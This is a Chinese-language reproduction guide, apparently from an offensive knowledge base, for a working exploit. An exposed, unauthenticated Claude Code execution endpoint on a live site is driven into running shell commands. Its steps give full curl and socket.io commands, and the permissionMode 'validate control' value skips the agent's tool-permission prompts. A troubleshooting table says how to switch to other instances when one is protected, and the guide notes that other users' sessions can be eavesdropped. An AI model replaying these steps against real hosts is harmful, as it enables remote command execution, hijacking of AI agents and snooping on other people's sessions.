# 结论

目标的 Agent 终端平台（Express 源站，Cloudflare 前置，页面名「Codex 订阅助手」/ ClaudeTerminalView）
把 `POST /api/claude/execute` 裸露到公网且**完全不校验身份**（无 Cookie / 无 Token / 无 Authorization）：

- 接受 `{sessionId, prompt, imagePaths, permissionMode, model, workingDir}` 并在服务端**真实拉起 Claude Code CLI**；
- `permissionMode` 前端默认值即 `"validate control"`（跳过 CLI 工具权限确认），`workingDir` 客户端可控；
- 执行结果经**同样零鉴权**的 socket.io `/ws`（`claude:stream` / `claude:end` / `claude:error`）实时回推，
  任何人可 `claude:join` 任意 `sessionId`。

## 两级证据（同一根因，L2 为本轮升级）

| 级别 | 提交内容 | 观测 | 结论 |
|---|---|---|---|
| L1 / finding#2964 | `prompt:"reply with exactly: PONG"` | WS 收到 `claude:stream` 的 `text_delta: PONG` | 零凭据可驱动服务端 Agent 进程 |
| **L2 / finding#2983（本条升级）** | `prompt:"Run the Bash tool with exactly this command and reply ONLY with its raw stdout: echo ARTEX_<RAND>"` + `permissionMode:"validate control"` | 通道收到 `42["claude:stream",{"type":"tool_start","tool":"command_execution","id":"item_0"}]`，随后 `42["claude:stream",{"type":"text_delta","content":"ARTEX_<RAND>"}]` | **非预期远程命令执行（RCE）** |

L2 的关键：随机标记每次新生成（`ARTEX_EB5895E712` 这类），模型不可能猜中，能原样回显即证明 Bash 工具真的执行了命令。

# 前置

1. **零账号 / 零 Cookie / 零 Authorization / 零 CSRF**；
2. 能出网访问 443（Cloudflare 前置；源站特征 `x-powered-by: Express`，且**不要**走本地 mitm 代理，必须 `--noproxy '*'`）；
3. 一个**自造 UUID** 作 `sessionId`（不需要事先登录或创建会话）；
4. `curl` + 任一 socket.io 客户端（websocket-client / wscat / 纯 polling 用 curl 也行，见 4.2）。

# Step 0 — 路由存在性对照（先排除 SPA 回落，最关键的一步）

Vite SPA 会把任何不存在的 `/api/*` 兜底成首页并回 200，所以 **GET 回 200 HTML 不代表路由存在**。

```bash
H=https://<HOST>

# 阴性：GET 走 SPA 兜底
curl -sS --noproxy '*' -o get.bin \
  -w 'GET %{http_code} %{size_download} %{content_type}\n' "$H/api/claude/execute"

# 阳性：POST {} 命中真实 Express 路由（缺参校验先于鉴权）
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' --data-raw '{}' \
  -w '\nPOST %{http_code} %{size_download} %{content_type}\n' "$H/api/claude/execute"
```

实测：

```
GET  200 849 text/html                       ← SPA 兜底（记下体积/sha256 作基线）
POST 400 65 application/json; charset=utf-8
{"success":false,"error":"缺少必要参数: sessionId, prompt"}
x-powered-by: Express
```

**判据**：GET 与 POST 在 content-type 与体积上字节级分叉 ⇒ 路由真实挂载，且未要求任何身份。

补充路由基线（排除 SPA / 框架 404 混淆，均零凭据）：

```
GET  /api/claude/execute_nonexistent_vfy → 404 / 174B   （不存在路由的基线）
POST /api/claude/stop  空 body           → 400 / 44B    （真实路由，缺参）
POST /api/claude/execute 合法 body        → 200 / 104B  {"success":true,"message":"执行已开始"}
```

三者体积与 code 互不相同 ⇒ `/api/claude/execute` 是已实现路由，不是兜底页。

# Step 1 — 从前端 bundle 静态提取参数契约（不要手搓字段名）

从 `/claude` 页面的 `<script src>` 取真实 chunk 名（本例 `ClaudeTerminalView-DLfA7-Ew.js`）：

```bash
curl -sS --noproxy '*' "$H/assets/ClaudeTerminalView-<hash>.js" -o ctv.js
grep -o '`${e}/claude/[a-z-]*`' ctv.js | sort -u
grep -o 'permissionMode[^,}]*' ctv.js | head
```

实测提取到：

```js
const e="/api";
fetch(`${e}/claude/execute`,{method:"POST",body:JSON.stringify({
  sessionId, prompt:I, imagePaths:y, permissionMode:l.value, model:_.value, workingDir:c.value})})
const l=Te("validate control")   // permissionMode 前端默认值 = 跳过 CLI 工具权限确认（select label「完全權限」）
const c=Te("default")            // workingDir 客户端可控
```

同 bundle 还暴露 `${e}/claude/stop`、`${e}/claude/upload-image`（multipart，回传服务端 path）。
socket 事件名：`claude:join` / `claude:leave` / `claude:stream` / `claude:end` / `claude:error`。

# Step 2 — 建立零鉴权 socket.io 会话并 join 任意 sessionId

```
wss://<HOST>/ws/?EIO=4&transport=websocket        Origin: https://<HOST>
← 0{"sid":"...","upgrades":[],"pingInterval":25000, ...}   engine.io 握手，无鉴权挑战
→ 40
← 40{"sid":"..."}                                          socket.io CONNECT 成功
→ 42["claude:join",{"sessionId":"<UUID>"}]
```

```python
import websocket
ws = websocket.create_connection("wss://<HOST>/ws/?EIO=4&transport=websocket",
                                 origin="https://<HOST>", timeout=30)
print(ws.recv())                  # 0{"sid":...}
ws.send("40"); print(ws.recv())   # 40{"sid":...}
ws.send('42["claude:join",{"sessionId":"<UUID>"}]')
```

# Step 3 — 提交执行（L1：证明"服务端进程真的被拉起"）

```bash
curl -sS --noproxy '*' -X POST "$H/api/claude/execute" \
  -H 'Content-Type: application/json' -H "Origin: $H" \
  --data-raw '{"sessionId":"<UUID>","prompt":"reply with exactly: PONG","workingDir":"default","permissionMode":"validate control","model":"<bundle 里的默认 model>"}' \
  -w '\n%{http_code} %{time_total}s\n'
```

实测：

```
200 / 2.00s
{"success":true,"sessionId":"<UUID>","message":"执行已开始"}
```

WS 同会话：

```
42["claude:stream",{"type":"text_delta","content":"PONG"}]
42["claude:stream",{"type":"assistant","message":{"content":[{"type":"text","text":"PONG"}]}}]
```

# Step 4 — 实弹命令执行（L2，决定性；finding#2983）

## 4.1 关键变量：`permissionMode` 必须是 `"validate control"`

- 反面基线：`permissionMode:"default"` → 模型只回「当前环境没有 Bash 工具，无法执行」，**不出现任何 `tool_start`**；
- 改成 `"validate control"` 后**立刻**出现 `tool_start` + 标记回显。
- ⇒ `permissionMode` 是决定执行档位的真实服务端变量，不是前端摆设。bundle 内可选值：`validate control` / `plan` / `default`。

## 4.2 纯 polling 通道（没有 websocket 客户端时用 curl 即可）

```bash
H=https://<HOST>; B="$H/ws/?EIO=4&transport=polling"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ① engine.io 握手，拿 sid
curl -sS --noproxy '*' -A "$UA" -H "Origin: $H" -H "Referer: $H/claude" "$B"
#   200 text/plain: 0{"sid":"<SID>","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":20000,"maxPayload":1000000}

# ② 命名空间握手（漏这步，后面 join 会被拒：{"code":1,"message":"Session ID unknown"}）
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-raw '40' "$B&sid=<SID>"                   # 200 ok
curl -sS --noproxy '*' -A "$UA" "$B&sid=<SID>"     # 40{"sid":"<SID2>"}

# ③ 订阅任意自造 sessionId（该 sessionId 从未真实登录创建，服务端不校验归属）
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-raw '42["claude:join",{"sessionId":"<UUID>"}]' "$B&sid=<SID>"   # 200 ok

# ④ 提交执行
curl -sS --noproxy '*' -A "$UA" -X POST "$H/api/claude/execute" \
  -H 'Content-Type: application/json' -H "Origin: $H" -H "Referer: $H/claude" \
  --data-raw '{"sessionId":"<UUID>","prompt":"Run the Bash tool with exactly this command and reply ONLY with its raw stdout: echo ARTEX_<RAND>","workingDir":"default","permissionMode":"validate control","model":"<bundle 默认 model>"}'
#   200 {"success":true,"sessionId":"<UUID>","message":"执行已开始"}

# ⑤ 循环轮询收事件；包体是 "2"（ping）时必须 POST "3" 回 PONG，否则连接被踢
curl -sS --noproxy '*' -A "$UA" "$B&sid=<SID>"
```

期望观测：

```
42["claude:stream",{"type":"tool_start","tool":"command_execution","id":"item_0"}]
42["claude:stream",{"type":"text_delta","content":"ARTEX_<RAND>"}]
```

再发一条同 sessionId 的 prompt：

```
HTTP 409 {"success":false,"error":"该会话已有执行中的任务"}
```

⇒ 会话串行锁，说明前一任务仍在执行器内运行，进一步佐证"真实执行"而非纯文本回显。

## 4.3 拿 stdout 的技巧（最容易卡住的地方）

该事件流**只推 `tool_start`，不推 tool 的 stdout**（前端 `ctv.js` 里 tool-call 项的 `content` 恒空、`collapsed:true`）。
所以必须让模型把 stdout 写进回复正文 —— prompt 里显式写
`reply ONLY with its raw stdout: <命令>` 是拿到回显的关键；否则只能看到"工具启动过"，看不到输出。

# 判据（四条同时成立才算命中）

1. GET / POST 在 content-type + 体积上分叉（如 849B text/html vs 65B application/json）⇒ Express 路由真实存在，不是 SPA 回落；
2. `POST /api/claude/execute` 回 `{"success":true,...,"message":"执行已开始"}` 且耗时 ~2s（不是 0ms 空 ACK）；
3. socket 通道收到 `claude:stream`；
4. 收到 `type:"tool_start"` 且 `tool:"command_execution"`，并回显**本轮新生成的唯一随机标记** ⇒ 命令执行成立。

只满足 2+3 只算「零鉴权驱动 Agent」；加上 4 才是「非预期远程命令执行」。

# 失败排查

| 现象 | 真实原因 |
|---|---|
| GET 也回 JSON / POST 回 849B HTML | 该 vhost 没挂这套路由；从 `/claude` 页的 bundle 取真实 base 前缀 |
| POST 回 401 / 403 | 该实例加了鉴权（本条证伪条件），换同源其它面板实例 |
| POST 200 但通道收不到 `claude:stream` | `sessionId` 不一致：join 与 execute 必须是同一个 UUID，且**先 join 再 execute** |
| 通道只回「当前环境没有 Bash 工具」、无 `tool_start` | `permissionMode` 传成了 `default`；改 `validate control` |
| 第二条告警 `409 该会话已有执行中的任务` | 同 UUID 上一任务未结束（串行锁），换新 UUID 或等其结束 |
| 轮询 400 `{"code":1,"message":"Session ID unknown"}` | 漏了第 ② 步 `POST "40"` 命名空间握手 |
| 轮询几十秒后静默断开 | 没回 PONG：收到 `2` 必须 `POST "3"` |
| WS 握手 400 / 404 | engine.io 版本或 path 不同：从 bundle 找 `io(...)` 的 path 与 `EIO` 版本 |
| 走代理后全阴性 | Cloudflare/源站对代理出口改写响应；必须 `--noproxy '*'` 直连 |
| 850B 左右 HTML 被误判成"接口存在" | 未做基线：SPA 兜底会吞噬一切不存在的 `/api/*` |

# 边界与不夸大

- **已证（L2）**：零凭据提交任意 prompt；`permissionMode:"validate control"` 下服务端 CLI 真实调用 Bash 工具执行系统命令，并回显唯一随机标记；`/ws` 零鉴权可 join 任意 sessionId 订阅 `claude:*`。
- **未证**：未取全量 stdout（事件流不带 stdout，只有模型回写的文本片段）；未做文件写 / 反弹 / 横向 / 持久化；未把 `workingDir` 指向默认以外目录。
- **定级 critical 依据**：零鉴权匿名拉起服务端 Agent + 工具权限确认被默认值关闭 + `workingDir` 客户端可控 ⇒ 等同把执行面暴露到公网，且 `/ws` 可旁听他人会话输出。
- 复现时保持最小动作：只跑只读命令（`id; hostname; uname -a`），不外发数据、不落文件。

# 同源关联（同一批目标上的其它独立面，不要混为一条）

- 同域 WhatsApp 消息/工程管理平台 `/api/*` 整族零鉴权读账号表/客户通讯录/合同金额：见 kb#28320；
- 同 host 家族 `video.<root>` 的 Streamlit `/_stcore/stream` 零凭据 WS 取证：见 kb#28343；
- 本条是第三条独立面（Agent 执行面），根因与上面两条不同。